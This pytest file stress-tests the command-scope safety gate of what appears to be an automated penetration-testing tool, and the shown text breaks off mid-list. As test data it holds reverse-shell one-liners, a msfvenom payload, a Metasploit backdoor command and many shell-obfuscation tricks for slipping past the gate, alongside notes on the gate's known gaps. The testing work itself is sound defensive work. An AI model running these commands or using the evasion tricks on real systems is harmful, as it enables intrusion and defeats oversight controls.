"""Stress tests for the tool safety layer (tools/base.py, cmdscan.py, shell.py, scope.py, files.py,
nmap.py, web.py, plugins.py, exploitdb.py, scope.yaml, config.yaml).

No network, no docker, no VM, no real DNS: a fake resolver is injected into Scope and run_process is
replaced by a recorder. Nothing here edits the repository.

Convention
- A plain test passes: the safety layer behaves correctly (or at least fails closed).
- `xfail(strict=True, reason="BUG[sev]: ...")` documents a real defect. When the defect is fixed the
  test XPASSes, strict mode turns that into a failure, and the marker must then be removed.

Outcome vocabulary for a kali_shell command (confirmer always answers "no"):
  RAN      the command reached the executor with no prompt at all
  CONFIRM  the user was asked (unchecked target / out of scope / destructive / exploit) and the answer was no
  HARD     refused with no prompt (excluded address, or active scanning off)
"""
from __future__ import annotations

import copy
import os
import time
from pathlib import Path
from types import SimpleNamespace

import pytest
import yaml

from core.config import ROOT, load_config
from tools import base
from tools.audit import AuditLog
from tools.base import ToolError, extract_targets, is_destructive
from tools.exploitdb import SearchExploit
from tools.files import WriteFile, check_path, write_denied
from tools.nmap import NmapScan
from tools.plugins import CommandPlugin, validate_spec
from tools.scope import Scope, extract_host
from tools.shell import HostShell, KaliShell
from tools.web import Ffuf, Nikto, Whatweb

# ---------------------------------------------------------------------------------------------- fixtures
SCOPE_DATA = {
    "engagement": "stress",
    "authorized_targets": {"cidrs": ["172.30.0.0/24"],
                           "domains": ["juice.lab.local", "dvwa.lab.local", "msf2.lab.local"]},
    "excluded": ["172.30.0.1"],
    "active_scanning": True,
    "require_confirmation_for": ["destructive", "out_of_scope", "exploit"],
}
DNS = {"juice.lab.local": ["172.30.0.12"], "dvwa.lab.local": ["172.30.0.11"], "msf2.lab.local": ["172.30.0.13"]}


def make_resolver(table=None):
    table = DNS if table is None else table

    def resolver(host):
        if host in table:
            return table[host]
        raise OSError("NXDOMAIN (stress resolver)")
    return resolver


class Confirmer:
    def __init__(self, answer=False):
        self.answer, self.prompts = answer, []

    def confirm(self, prompt):
        self.prompts.append(prompt)
        return self.answer


@pytest.fixture
def lab(tmp_path, monkeypatch):
    cfg = load_config()
    cfg["tools"]["kali"]["backend"] = "docker"
    cfg["tools"]["audit_log"] = str(tmp_path / "audit.jsonl")
    calls: list = []

    def fake_run(argv, timeout=300, cwd=None):
        calls.append(argv)
        return base.ProcResult(0, "", "")

    for mod in ("tools.base", "tools.shell", "tools.nmap", "tools.web", "tools.exploitdb", "tools.plugins"):
        monkeypatch.setattr(f"{mod}.run_process", fake_run, raising=False)
    L = SimpleNamespace(cfg=cfg, calls=calls, tmp=tmp_path, scope=Scope(SCOPE_DATA, make_resolver()),
                        audit=AuditLog(cfg["tools"]["audit_log"]), confirmer=Confirmer(False))

    def mk(cls, **kw):
        return cls(cfg, L.confirmer, kw.get("scope", L.scope), L.audit)
    L.mk = mk

    def gate(cmd, tool_cls=KaliShell):
        """Run `cmd` through the real gate; return (outcome, plan)."""
        L.calls.clear()
        L.confirmer.prompts.clear()
        tool = mk(tool_cls)
        tool.run(command=cmd)
        plan = tool.plan({"command": cmd})
        if L.calls:
            return "RAN", plan
        return ("CONFIRM" if L.confirmer.prompts else "HARD"), plan
    L.gate = gate
    return L


def lines(block: str) -> list[str]:
    return [ln for ln in block.strip().splitlines() if ln.strip()]


# ================================================================================================
# 1. COMMON USABILITY: everyday lab commands must run with no prompt and not be flagged destructive
# ================================================================================================
COMMON_OK = lines(r"""
nmap -sC -sV -p- -oA scans/full 172.30.0.12
nmap -sV -sC -oN out.txt 172.30.0.11
nmap --script vuln 172.30.0.13
nmap -Pn -p 80,443 172.30.0.12
nmap -sU --top-ports 100 172.30.0.13
nmap -p- --min-rate 5000 -oG - 172.30.0.12
nmap -sV --script=http-enum 172.30.0.11 -p80
nmap -sV 172.30.0.2-20
nmap -sV juice.lab.local
nmap -sC -sV dvwa.lab.local -oN dvwa.txt
gobuster dir -u http://172.30.0.11 -w /usr/share/wordlists/dirb/common.txt -o gb.txt
gobuster dir -u http://dvwa.lab.local/ -w /usr/share/wordlists/dirb/common.txt -x php,txt -t 50
gobuster vhost -u http://172.30.0.11 -w subs.txt
gobuster dns -d juice.lab.local -w subs.txt
ffuf -u http://172.30.0.12/FUZZ -w /usr/share/wordlists/dirb/common.txt -mc 200,301
ffuf -w wl.txt -u http://172.30.0.11/login.php -X POST -d "user=admin&pass=FUZZ" -fc 302
feroxbuster -u http://172.30.0.11 -w /usr/share/seclists/Discovery/Web-Content/raft-medium-directories.txt -o ferox.txt
feroxbuster --url http://juice.lab.local:3000 -t 50
nikto -h http://172.30.0.11
nikto -h 172.30.0.11 -p 80 -o nikto.txt
whatweb -a 3 http://172.30.0.11
whatweb http://juice.lab.local:3000
curl -sI http://172.30.0.11/
curl -b "PHPSESSID=abc; security=low" http://172.30.0.11/vulnerabilities/sqli/?id=1
curl -X POST -d "username=admin&password=password&Login=Login" http://172.30.0.11/login.php -c cookies.txt
curl -k https://172.30.0.12/ -o /tmp/page.html
curl -s http://juice.lab.local:3000/rest/products/search?q=apple | jq .
curl -s -X POST http://172.30.0.12:3000/rest/user/login -H "Content-Type: application/json" -d '{"email":"a@b.c","password":"x"}'
curl -v --max-time 10 http://dvwa.lab.local/
wget -r -np http://172.30.0.11/
wget http://172.30.0.11/robots.txt -O robots.txt
wget --header="Cookie: a=b" http://172.30.0.11/secret
john --wordlist=/usr/share/wordlists/rockyou.txt hashes.txt
john --show hashes.txt
hashcat -m 0 -a 0 hashes.txt /usr/share/wordlists/rockyou.txt
hashcat -m 1000 hash.txt rockyou.txt --force
enum4linux-ng -A 172.30.0.13
enum4linux -a 172.30.0.13
smbclient //172.30.0.13/tmp -N
smbclient -L //172.30.0.13 -N
smbmap -H 172.30.0.13
netexec smb 172.30.0.13 -u '' -p ''
searchsploit apache 2.4
searchsploit --nmap scan.xml
nc -nv 172.30.0.13 21
nc 172.30.0.12 3000
ssh -i key.pem user@172.30.0.12
ssh msfadmin@172.30.0.13
ssh -o StrictHostKeyChecking=no -i ~/.ssh/id_rsa root@172.30.0.12
scp loot.tar.gz user@172.30.0.12:/tmp/
scp -i key.pem user@172.30.0.12:/etc/passwd .
tar czf loot.tar.gz loot/
tar xzf archive.tar.gz -C /tmp/work
gzip -d rockyou.txt.gz
gunzip -k rockyou.txt.gz
base64 -d payload.b64 > payload.bin
echo "dGVzdA==" | base64 -d
cat hashes.txt | sort -u | wc -l
grep -rn "password" /tmp/loot
grep -E "^[0-9]+/tcp" scans/full.nmap | awk '{print $1}'
awk -F: '{print $1}' /tmp/passwd.txt
sed -n '1,10p' out.txt
sed 's/foo/bar/g' file.txt > fixed.txt
cut -d: -f1 /tmp/passwd.copy | sort | uniq
echo test > /tmp/x
echo "hello" >> notes.txt
mkdir -p loot && cd loot && nmap -sV 172.30.0.12 -oN scan.txt
ls -la /tmp
cat /etc/passwd
cat /etc/hosts
id; whoami; uname -a
find / -perm -4000 -type f 2>/dev/null
find /tmp -name "*.txt"
pip install requests
pip3 install --user impacket
pipx install netexec
apt install -y seclists
apt-get update
dig @172.30.0.6 juice.lab.local
dig +short juice.lab.local
host juice.lab.local
nslookup dvwa.lab.local
ping -c 3 172.30.0.12
traceroute 172.30.0.12
whois 172.30.0.12
openssl s_client -connect 172.30.0.12:443
wpscan --url http://172.30.0.11/wp
searchsploit vsftpd 2.3.4
xxd shell.elf | head
strings binary | grep -i flag
file shell.elf
chmod 755 /tmp/x.sh
mv loot.txt /tmp/loot2.txt
tcpdump -i eth0 -w cap.pcap host 172.30.0.12
tshark -r cap.pcap -Y http
impacket-smbclient user@172.30.0.13
impacket-psexec admin@172.30.0.13
curl -s http://172.30.0.11/ | grep -i "form"
nmap 172.30.0.12 -p 80 | tee scan.txt
nmap -sV 172.30.0.12 2>&1 | head -20
7z x loot.7z
unzip loot.zip
python3 -m pip install requests
python3 -m venv venv
python3 -c "print(1)"
node server.js
gcc -o a.out shell.c
strings libc.so.6 | grep GLIBC
objdump -d a.out | head
ssh-keygen -f id_rsa -N ''
chmod 600 id_rsa
cat id_rsa.pub
cp shell.php /tmp/
cat linpeas.sh | head
openssl x509 -in cert.pem -text
cat payload.ps1
sqlite3 data.db 'select 1'
hashcat -m 22000 cap.22000 rockyou.txt
cat /usr/share/nmap/scripts/http-title.nse
nmap --script ./my.nse 172.30.0.12
ls *.sql
grep password config.inc.php
grep -i version README.md
cat docker-compose.yml
cat Dockerfile
cat package.json
cat .htaccess
cat wp-config.php.bak
cat jquery.min.js
cat site.example.com.conf
cat /etc/nginx/sites-enabled/default
echo "user@example.com" > emails.txt
echo "password" | tee pw.txt
curl -s http://172.30.0.12:3000/ftp/acquisitions.md -o a.md
curl -O http://172.30.0.12:3000/ftp/package.json.bak
wget http://172.30.0.12:3000/ftp/eastere.gg
cat ~/.ssh/known_hosts
cd /tmp && ls
cd ~/loot && ls
export TARGET=172.30.0.12
nc -zv 172.30.0.13 1-1000
nc -zv 172.30.0.13 21-25
nc -w 3 172.30.0.13 80 <<< "GET / HTTP/1.0"
echo -e "GET / HTTP/1.0\r\n\r\n" | nc 172.30.0.12 3000
printf 'GET / HTTP/1.0\r\n\r\n' | nc 172.30.0.12 3000
nmap 172.30.0.12,13
nmap 172.30.0.12 172.30.0.13
nmap 172.30.0.11-13
nmap 172.30.0.2-254
nmap 172.30.0.2,3,4
nmap -sV -p- 172.30.0.12 --open -T4 -v
nmap -sV -p- 172.30.0.12 -oA /tmp/scan
nmap --script smb-vuln* 172.30.0.13
nmap --script "smb-vuln-*" 172.30.0.13
nmap -p 445 --script smb-os-discovery 172.30.0.13
nmap -sV --version-intensity 5 172.30.0.13
nmap -O 172.30.0.13
nmap -sV -e eth1 172.30.0.13
nmap -S 172.30.0.6 172.30.0.13
nmap --script-args userdb=users.txt,passdb=pass.txt 172.30.0.13
nmap --max-retries 1 -n 172.30.0.13
curl -H "Host: juice.lab.local" http://172.30.0.12/
curl -H "Origin: http://juice.lab.local" http://172.30.0.12/
curl -e http://juice.lab.local http://172.30.0.12/
curl -A "Mozilla/5.0 (X11; Linux x86_64)" http://172.30.0.12/
curl "http://172.30.0.11/vulnerabilities/fi/?page=http://127.0.0.1/x"
curl "http://172.30.0.11/?redirect=http://example.com"
curl --data-urlencode "q=a b" http://172.30.0.11/
curl -F "file=@shell.php" http://172.30.0.11/upload
curl --path-as-is http://172.30.0.11/../../etc/passwd
curl --cookie-jar c.txt http://172.30.0.11/
curl -x http://172.30.0.6:8080 http://172.30.0.11/
john --wordlist=rockyou.txt --format=raw-md5 hashes.txt
ssh -p 2222 user@172.30.0.13
ssh user@juice.lab.local
ssh -N -L 8080:127.0.0.1:80 user@172.30.0.12
ssh user@172.30.0.12 'cat /etc/passwd'
ssh user@172.30.0.12 "id; uname -a"
sshpass -p pass ssh user@172.30.0.13
sshpass -p toor ssh -o StrictHostKeyChecking=no root@172.30.0.13 id
scp -r user@172.30.0.12:/var/www ./
rsync -av user@172.30.0.12:/var/www ./www
smbclient //172.30.0.13/tmp -N -c 'ls'
smbclient //172.30.0.13/tmp -U 'user%pass'
mount -t cifs //172.30.0.13/tmp /mnt -o guest
showmount -e 172.30.0.13
rpcclient -U "" -N 172.30.0.13
rpcclient -U "" -N 172.30.0.13 -c enumdomusers
ldapsearch -x -H ldap://172.30.0.13 -b "dc=x"
snmpwalk -v2c -c public 172.30.0.13
mysql -h 172.30.0.13 -u root
psql -h 172.30.0.13 -U postgres
redis-cli -h 172.30.0.13
telnet 172.30.0.13 23
ftp 172.30.0.13
ping -c 4 172.30.0.13
arp-scan -l
masscan 172.30.0.2-254 -p80 --rate 1000
rustscan -a 172.30.0.12
dnsrecon -d juice.lab.local
dnsenum juice.lab.local
dig axfr @172.30.0.6 juice.lab.local
dig axfr juice.lab.local @172.30.0.6
host -t mx juice.lab.local
wafw00f http://172.30.0.11
droopescan scan drupal -u http://172.30.0.11
joomscan -u http://172.30.0.11
nuclei -u http://172.30.0.11
nuclei -u http://juice.lab.local:3000 -t cves/
httpx -u http://172.30.0.11
dirb http://172.30.0.11
dirb http://172.30.0.11 /usr/share/wordlists/dirb/common.txt
dirsearch -u http://172.30.0.11
wfuzz -c -z file,wl.txt --hc 404 http://172.30.0.11/FUZZ
commix --url="http://172.30.0.11/?x=1"
xsstrike -u "http://172.30.0.11/?q=1"
dalfox url http://172.30.0.11
testssl.sh 172.30.0.12:443
sslscan 172.30.0.12:443
sslyze 172.30.0.12:443
openssl s_client -connect 172.30.0.12:443 -servername juice.lab.local
rlwrap nc -lvnp 4444
ngrok http 80
searchsploit -x 12345
searchsploit -p 12345
searchsploit -t vsftpd
searchsploit --exclude="dos" apache
""")  # noqa: E501


@pytest.mark.parametrize("cmd", COMMON_OK)
def test_common_lab_command_runs_without_prompt(lab, cmd):
    outcome, plan = lab.gate(cmd)
    assert outcome == "RAN", (cmd, lab.confirmer.prompts[:1])
    assert not plan.destructive


def test_common_list_is_big_enough():
    assert len(COMMON_OK) >= 80


# Tools the policy says must ask (require_confirmation_for: exploit). These are expected, not bugs.
EXPECTED_EXPLOIT_CONFIRM = lines(r"""
sqlmap -u "http://172.30.0.11/vulnerabilities/sqli/?id=1&Submit=Submit" --cookie="PHPSESSID=x; security=low" --batch --dbs
hydra -l admin -P /usr/share/wordlists/rockyou.txt ssh://172.30.0.13
hydra -L users.txt -P pass.txt 172.30.0.13 ftp
msfconsole -q -x 'use exploit/unix/ftp/vsftpd_234_backdoor; set RHOSTS 172.30.0.13; run; exit'
msfvenom -p linux/x64/shell_reverse_tcp LHOST=172.30.0.6 LPORT=4444 -f elf -o shell.elf
searchsploit -m 12345
python3 exploit.py 172.30.0.13
""")  # noqa: E501


@pytest.mark.parametrize("cmd", EXPECTED_EXPLOIT_CONFIRM)
def test_exploit_class_tools_ask_first(lab, cmd):
    outcome, _ = lab.gate(cmd)
    assert outcome == "CONFIRM"
    assert "EXPLOIT" in lab.confirmer.prompts[0] or "could not check" in lab.confirmer.prompts[0]


@pytest.mark.parametrize("cmd", [
    "medusa -h 172.30.0.13 -u msfadmin -P pw.txt -M ssh",
    "msfconsole -q -x 'search vsftpd; exit'",
])
def test_exploit_class_with_no_unchecked_target_asks_only_for_exploit(lab, cmd):
    """Test changed: these were listed as 'must run silently', but medusa/msfconsole are exploit-class, so the
    exploit confirmation is by design. What must NOT appear is the 'could not check every target' prompt."""
    outcome, _ = lab.gate(cmd)
    assert outcome == "CONFIRM"
    assert len(lab.confirmer.prompts) == 1 and "EXPLOIT" in lab.confirmer.prompts[0]


def test_git_clone_of_public_repo_asks_instead_of_hard_block(lab):
    outcome, _ = lab.gate("git clone https://github.com/danielmiessler/SecLists.git")
    assert outcome == "CONFIRM"          # out of scope, but the user can approve it


# ---- false positives (annoying): each should run silently (or at least not be a hard block)
FP_EXT_CMDS = lines(r"""
cat dump.sql
tar xf archive.tar.xz
tar xzf backup.tgz
cat report.pdf
cat notes.docx
cat style.css
cat main.go
cat Cargo.toml
cat web.config
cat shell.aspx
tcpdump -r cap.pcapng
sqlite3 app.sqlite .tables
hashcat --show cap.hccapx
john --format=NT hash.pot
keepass2john db.kdbx > hash.txt
base64 -d payload.b64 | tee out.dat
xxd -r -p x.hex > x.bin
python3 -m http.server 8000
python3 -m json.tool out.json
grep -r "foo.bar" /tmp/loot
""")


@pytest.mark.parametrize("cmd", FP_EXT_CMDS)
def test_fp_local_file_extension_taken_for_hostname(lab, cmd):
    outcome, _ = lab.gate(cmd)
    assert outcome == "RAN", lab.confirmer.prompts[:1]


FP_SWEEP_CMDS = lines(r"""
nmap -sn 172.30.0.0/24
nmap -sS -T4 -A 172.30.0.0/24
nmap -p 22 --open 172.30.0.0/24 -oG -
nmap --exclude 172.30.0.1 172.30.0.0/24
nmap 172.30.0.0/28 --exclude 172.30.0.1
crackmapexec smb 172.30.0.0/24
fping -a -g 172.30.0.0/24
arp-scan 172.30.0.0/24
netdiscover -r 172.30.0.0/24
masscan 172.30.0.0/24 -p80
""")


@pytest.mark.parametrize("cmd", FP_SWEEP_CMDS)
def test_fp_lab_subnet_sweep_is_hard_blocked(lab, cmd):
    outcome, _ = lab.gate(cmd)
    assert outcome != "HARD"


FP_UNCHECKED_CMDS = lines(r"""
crackmapexec smb 172.30.0.13 -u admin -p pass --shares
nxc ssh 172.30.0.12 -u root -p toor
evil-winrm -i 172.30.0.13 -u admin -p pass
curl -u admin:password http://172.30.0.11/
wpscan --url http://172.30.0.11/wp --enumerate u
ffuf -u http://juice.lab.local:3000/rest/FUZZ -w wl.txt -o out.json -of json
""")


@pytest.mark.parametrize("cmd", FP_UNCHECKED_CMDS)
def test_fp_known_flag_value_read_as_host(lab, cmd):
    outcome, _ = lab.gate(cmd)
    assert outcome == "RAN", lab.confirmer.prompts[:1]



@pytest.mark.parametrize("cmd", [c for c in lines(r"""
nc -lvnp 4444
nc -nlvp 9001
ncat -lvp 4444 --ssl
socat TCP-LISTEN:4444,reuseaddr,fork -
""")])
def test_fp_listener_or_offline_use_asks(lab, cmd):
    outcome, _ = lab.gate(cmd)
    assert outcome == "RAN", lab.confirmer.prompts[:1]



@pytest.mark.parametrize("cmd", [c for c in lines(r"""
curl -s -H "X-Forwarded-For: 127.0.0.1" http://172.30.0.11/admin
curl -H "Referer: http://evil.com" http://172.30.0.12/
curl -d "url=http://127.0.0.1/" http://172.30.0.11/ssrf
ffuf -H "Host: FUZZ.lab.local" -u http://172.30.0.11 -w subs.txt
""")])
def test_fp_ip_inside_header_or_body_is_not_a_target(lab, cmd):
    outcome, _ = lab.gate(cmd)
    assert outcome == "RAN", lab.confirmer.prompts[:1]


@pytest.mark.parametrize("cmd", [c for c in lines(r"""
chmod +x exploit.py
cp exploit.py /tmp/
gcc exploit.c -o exploit
cat exploit.py
""")])
def test_fp_exploit_in_filename(lab, cmd):
    outcome, _ = lab.gate(cmd)
    assert outcome == "RAN"


def test_fp_pipe_to_python_json_tool(lab):
    outcome, plan = lab.gate("curl -s http://172.30.0.12:3000/api/Users | python3 -m json.tool")
    assert outcome == "RAN" and not plan.destructive


def test_fp_variable_assigned_to_in_scope_literal(lab):
    outcome, _ = lab.gate("export TARGET=172.30.0.12; nmap -sV $TARGET")
    assert outcome == "RAN"


# ================================================================================================
# 2. UNCOMMON BYPASSES: out-of-scope / unverifiable targets must never reach the executor silently
# ================================================================================================
BYPASS_ATTEMPTS = lines(r"""
nmap １７２.３０.０.５
nmap 8。8。8。8
nmap 8.8​.8.8
nmap ::ffff:8.8.8.8
nmap ::ffff:808:808
curl http://[::ffff:8.8.8.8]/
curl http://[::ffff:808:808]/
nmap fe80::1%eth0
curl 'http://[fe80::1%25eth0]/'
nmap 172.30.0.0/23
nmap 0.0.0.0/0
nmap 0/0
nmap 172.30.0-1.5
nmap 172.30.0.*
nmap 172.30.*.5
nmap 172.30.0.1,2,3
nmap 172.30.0.5,8.8.8.8
nmap 172.30.0.5 8.8.8.8
nmap 172.30-31.0.5
nmap 172.30.0.5,172.31.0.5
nmap 172.30.0.[1-5]
nmap 8.8.8.0-255
nmap 8.8.8.8/32
curl http://%31%37%32.30.0.5/
curl http://%38.8.8.8/
curl http://8.8.8.8:80/
curl http://172.30.0.5@8.8.8.8/
curl http://8.8.8.8#@172.30.0.5/
curl http://172.30.0.5:80@8.8.8.8:80/
curl 'http://user:pw@8.8.8.8/'
curl HTTP://8.8.8.8/
curl HTTP://EXAMPLE.COM/
curl example.com:80
curl example.com.
curl 8.8.8.8.
nmap 8.8.8.8.
curl http://8.8.8.8./
curl juice.lab.local.evil.com
curl http://juice.lab.local@evil.com/
curl -x http://8.8.8.8:3128 http://172.30.0.5/
curl --proxy 8.8.8.8:3128 http://172.30.0.5/
curl --socks5 8.8.8.8:1080 http://172.30.0.5/
curl -x socks5h://8.8.8.8:1080 http://172.30.0.5/
curl --interface 8.8.8.8 http://172.30.0.5/
curl -K cfg.txt
curl --config cfg.txt
curl -T file ftp://8.8.8.8/
wget -i urls.txt
wget -e use_proxy=yes -e http_proxy=8.8.8.8:3128 http://172.30.0.5/
ssh -J 8.8.8.8 user@172.30.0.5
ssh -J user@8.8.8.8 172.30.0.5
ssh -o ProxyCommand="nc 8.8.8.8 22" 172.30.0.5
ssh -oProxyJump=8.8.8.8 user@172.30.0.5
ssh -p 22 8.8.8.8
ssh user@8.8.8.8
ssh root@juice
ssh myserver
ssh -F config myhost
dig @8.8.8.8 juice.lab.local
dig juice.lab.local @8.8.8.8
dig -t TXT x +short @1.1.1.1
host juice.lab.local 8.8.8.8
nslookup juice.lab.local 8.8.8.8
nslookup -type=any x 1.1.1.1
dig -x 8.8.8.8
dig +trace example.com
dig example.com
ping 8.8.8.8
ping -I eth0 8.8.8.8
nmap $(cat t)
nmap `cat t`
nmap $(echo 8.8.8.8)
nmap "$(cat t)"
nmap ${T}
nmap $T
export T=8.8.8.8; nmap $T
nmap $'\x38.8.8.8'
nmap $'8\x2e8.8.8'
nmap $'\070.8.8.8'
nmap "8"".8.8.8"
nmap 8''.8.8.8
nmap 8\.8.8.8
nmap {8.8.8.8,172.30.0.5}
nmap 8.8.8.{8,9}
nmap 172.30.0.{5,8.8.8.8}
nmap 8.8.{8..9}.8
nmap 8.8.8.8 # 172.30.0.5
nmap 172.30.0.5 #; nmap 8.8.8.8
nmap 172.30.0.5 && nmap 8.8.8.8
nmap 172.30.0.5 ; nmap 8.8.8.8
nmap 172.30.0.5 || nmap 8.8.8.8
nmap 172.30.0.5 & nmap 8.8.8.8
nmap 172.30.0.5 | nmap 8.8.8.8
nmap 172.30.0.5 `nmap 8.8.8.8`
sh <<< "nmap 8.8.8.8"
bash <<< 'curl 8.8.8.8'
IFS=,; nmap 8.8.8.8
n${x}map 8.8.8.8
nm""ap 8.8.8.8
nm\ap 8.8.8.8
'nmap' 8.8.8.8
"nmap" 8.8.8.8
\nmap 8.8.8.8
alias n=nmap; n 8.8.8.8
f(){ nmap "$@"; }; f 8.8.8.8
function f { nmap $1; }; f 8.8.8.8
command nmap 8.8.8.8
builtin command nmap 8.8.8.8
/usr/bin/nmap 8.8.8.8
./nmap 8.8.8.8
exec nmap 8.8.8.8
nohup nmap 8.8.8.8
nohup nmap 8.8.8.8 &
setsid nmap 8.8.8.8
torsocks nmap 8.8.8.8
torsocks curl 8.8.8.8
busybox nc 8.8.8.8 80
busybox nmap 8.8.8.8
busybox wget http://8.8.8.8/
busybox telnet 8.8.8.8
nice nmap 8.8.8.8
nice -n 10 nmap 8.8.8.8
ionice -c3 nmap 8.8.8.8
stdbuf -oL nmap 8.8.8.8
stdbuf -o0 curl 8.8.8.8
env -i nmap 8.8.8.8
env -i bash -c 'nmap 8.8.8.8'
env -u X nmap 8.8.8.8
env nmap 8.8.8.8
env PATH=/x nmap 8.8.8.8
timeout 5 nmap 8.8.8.8
timeout -s KILL 5 nmap 8.8.8.8
timeout --foreground 5 nmap 8.8.8.8
sudo nmap 8.8.8.8
sudo -E nmap 8.8.8.8
sudo -- nmap 8.8.8.8
sudo env nmap 8.8.8.8
doas nmap 8.8.8.8
xargs -a t nmap
cat t | xargs nmap
echo 8.8.8.8 | xargs nmap
echo 8.8.8.8 | xargs -I{} nmap {}
parallel nmap ::: 8.8.8.8
find . -exec nmap 8.8.8.8 \;
find . -name x -exec curl 8.8.8.8 {} +
watch nmap 8.8.8.8
flock /tmp/l nmap 8.8.8.8
script -c "nmap 8.8.8.8" /dev/null
screen -dmS x nmap 8.8.8.8
tmux new -d 'nmap 8.8.8.8'
echo 'nmap 8.8.8.8' | at now
echo 'nmap 8.8.8.8' | bash
echo 'nmap 8.8.8.8' | sh
echo 'nmap 8.8.8.8' | sudo bash
echo 'nmap 8.8.8.8' > /tmp/a.sh; bash /tmp/a.sh
printf 'nmap 8.8.8.8' | sh
echo bmFwIDguOC44Ljg= | base64 -d | sh
eval "$(echo nmap 8.8.8.8)"
eval nmap 8.8.8.8
python3 -c "import socket; s=socket.socket(); s.connect(('8.8.8.8',80))"
python3 -c "import socket;socket.create_connection(('8.8.8.8',80))"
python3 -c 'import urllib.request as u; u.urlopen("http://8.8.8.8")'
python3 -c 'import requests; requests.get("http://8.8.8.8")'
python3 s.py 8.8.8.8
python3 -m http.client 8.8.8.8
python3 -m urllib.request http://8.8.8.8
perl -e 'use IO::Socket; IO::Socket::INET->new("8.8.8.8:80")'
ruby -rsocket -e 'TCPSocket.new("8.8.8.8",80)'
php -r 'fsockopen("8.8.8.8",80);'
node -e 'require("net").connect(80,"8.8.8.8")'
awk 'BEGIN{system("nmap 8.8.8.8")}'
nc 8.8.8.8 80
nc -e /bin/sh 8.8.8.8 4444
nc 172.30.0.5 80 -s 8.8.8.8
socat - TCP:8.8.8.8:80
socat TCP:8.8.8.8:80 -
socat EXEC:sh TCP:8.8.8.8:80
socat - OPENSSL:8.8.8.8:443
socat tcp-connect:8.8.8.8:80 -
telnet 8.8.8.8
telnet 8.8.8.8 80
ftp 8.8.8.8
sftp user@8.8.8.8
mysql -h 8.8.8.8
psql -h 8.8.8.8
redis-cli -h 8.8.8.8
mongo 8.8.8.8
rdesktop 8.8.8.8
xfreerdp /v:8.8.8.8
rpcclient -U '' 8.8.8.8
smbclient //8.8.8.8/share
smbclient \\\\8.8.8.8\\share
showmount -e 8.8.8.8
snmpwalk -v2c -c public 8.8.8.8
git clone http://8.8.8.8/x.git
git clone ssh://8.8.8.8/x
openssl s_client -connect 8.8.8.8:443
openssl s_client 8.8.8.8:443
ncat --ssl 8.8.8.8 443
hping3 8.8.8.8
arping 8.8.8.8
nping 8.8.8.8
masscan 8.8.8.8 -p80
masscan 0.0.0.0/0 -p80
zmap 8.8.8.8
fping 8.8.8.8
mtr 8.8.8.8
tracepath 8.8.8.8
lynx http://8.8.8.8
links 8.8.8.8
w3m 8.8.8.8
aria2c http://8.8.8.8/x
http GET 8.8.8.8
httpx -u 8.8.8.8
nuclei -u http://8.8.8.8
dirsearch -u http://8.8.8.8
dirb http://8.8.8.8
wfuzz -u http://8.8.8.8/FUZZ -w x
msfconsole -x "use x; set RHOSTS 8.8.8.8; run"
msfconsole -q -x 'set RHOST 8.8.8.8'
msfconsole -r x.rc
sqlmap -u http://8.8.8.8/?id=1
hydra -l a -p b 8.8.8.8 ssh
hydra -l a -p b ssh://8.8.8.8
medusa -h 8.8.8.8 -u a -p b -M ssh
patator ssh_login host=8.8.8.8
ncrack 8.8.8.8:22
crackmapexec smb 8.8.8.8
crackmapexec smb 8.8.8.8/32
impacket-psexec a@8.8.8.8
GetNPUsers.py -dc-ip 8.8.8.8 d/
evil-winrm -i 8.8.8.8 -u a -p b
arpspoof -i eth0 -t 8.8.8.8 172.30.0.5
""")


@pytest.mark.parametrize("cmd", BYPASS_ATTEMPTS)
def test_bypass_attempt_never_runs_silently(lab, cmd):
    outcome, _ = lab.gate(cmd)
    assert outcome in ("CONFIRM", "HARD"), cmd


def _bug(reason, sev="high"):
    return pytest.mark.xfail(strict=True, reason=f"BUG[{sev}]: {reason}")


def _bugs(cmds, reason, sev="high"):
    """These commands were known gaps; the defects are fixed, so they are plain cases now."""
    return list(cmds)


BYPASS_BUGS = (
    _bugs(lines(r"""
for t in $(cat targets.txt); do nmap $t; done
while read t; do nmap $t; done < hosts.txt
cat hosts.txt | while read t; do nmap $t; done
for t in `cat t`; do curl $t; done
if true; then nmap $T; fi
{ nmap $T; }
! nmap $T
until false; do curl "$U"; done
while true; do nc $H 80; done
coproc nmap $T
"""), "cmdscan.analyse/unwrap never skip shell reserved words (do, then, else, {, !, coproc), so the network program "
          "after them is not recognised and a variable/file-driven target list is never flagged unchecked")
    + _bugs(lines(r"""
$(echo bmFwIDguOC44Ljg= | base64 -d)
`echo bmFwIDguOC44Ljg= | base64 -d`
"$(echo bmFwIDguOC44Ljg= | base64 -d)"
bash -c "$(echo bmFwIDguOC44Ljg= | base64 -d)"
sh -c "$(echo bmFwIDguOC44Ljg= | base64 -d)"
bash -c "$(cat x.sh)"
python3 -c "$(echo aW1wb3J0IHNvY2tldA== | base64 -d)"
env -S "$X"
T=$(echo OC44LjguOA== | base64 -d); N=nm; ${N}ap $T
. <(echo hi)
source <(cat x.sh)
"""), "a command whose program or -c string comes from $(...) / backticks / ${VAR}prefix is not analysed and not "
          "flagged unchecked or destructive (also hides `rm -rf /`)")
    + _bugs(lines(r"""
nmap${IFS}8.8.8.8
"""), "program and target glued with ${IFS} form one word; neither the program name nor the IP is recognised")
    + _bugs(lines(r"""
bash -i >& /dev/tcp/8.8.8.8/4444 0>&1
exec 3<>/dev/tcp/8.8.8.8/80
echo x > /dev/tcp/8.8.8.8/80
cat < /dev/tcp/8.8.8.8/80
echo x >/dev/udp/8.8.8.8/53
bash -c 'exec 3<>/dev/tcp/8.8.8.8/80'
ssh 172.30.0.5 'bash -i >& /dev/tcp/8.8.8.8/80 0>&1'
awk 'BEGIN{print |& "/inet/tcp/0/8.8.8.8/80"}'
"""), "bash /dev/tcp|udp/HOST/PORT (classic reverse shell) and gawk /inet/tcp/0/HOST/PORT: words starting with '/' "
          "are skipped by _extract_plain, so the host is never extracted")
    + _bugs(lines(r"""
curl --resolve juice.lab.local:80:8.8.8.8 http://juice.lab.local/
curl --connect-to juice.lab.local:80:8.8.8.8:80 http://juice.lab.local/
"""), "--resolve / --connect-to send the in-scope host name to an arbitrary address; only the URL host is "
          "checked", "med")
    + _bugs(lines(r"""
nmap 172.30.0.2,1
nmap 172.30.0.5,1,2
nmap 172.30.0.2,0-5
nmap 172.30.0.2,1-3
"""), "nmap octet lists/ranges after a comma are not expanded: only the first address is checked, so the excluded "
          "gateway 172.30.0.1 is scanned (excluded = 'never overridable')")
    + _bugs(lines(r"""
rsync -av x 8.8.8.8:/tmp
rsync -av x user@8.8.8.8:/tmp
rsync -av 8.8.8.8::mod
mount -t cifs //8.8.8.8/x /mnt
